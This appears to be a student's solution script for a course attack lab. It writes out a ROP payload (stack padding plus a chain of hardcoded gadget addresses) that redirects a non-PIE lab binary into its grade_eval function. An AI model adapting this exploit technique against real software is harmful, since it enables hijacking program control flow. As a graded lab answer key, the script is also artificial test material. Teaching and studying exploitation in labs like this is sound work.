#!/usr/bin/env python3
"""Task 3: 用 ROP 攻击 attack/dark-calc-nx（栈不可执行 + 栈地址随机）。

text 段不是 PIE，地址固定，因此不需要知道栈地址：只要把返回地址换成
一段 gadget 链，把参数 4 放进 edi，再跳到 grade_eval 即可。

    0x401636  ret              ; 只为让栈 16 字节对齐（printf 需要）
    0x401a33  pop rdi; ret     ; __libc_csu_init 尾声里的 5f c3
    0x0000000000000004         ; 参数
    0x401978  grade_eval       ; 打印 "Hope A will be your grade!"
    0x4016e0  exit@plt         ; 收尾

payload = 24 字节填充（16 缓冲区 + 8 saved rbp）+ 这条链。
"""
import struct
import sys


def p64(x: int) -> bytes:
    return struct.pack("<Q", x)


RET_ALIGN = 0x401636
POP_RDI = 0x401A33
GRADE_EVAL = 0x401978
EXIT_PLT = 0x4016E0

chain = b"".join([
    p64(RET_ALIGN),
    p64(POP_RDI),
    p64(4),
    p64(GRADE_EVAL),
    p64(EXIT_PLT),
])

payload = b"\x90" * 24 + chain

sys.stdout.buffer.write(payload)
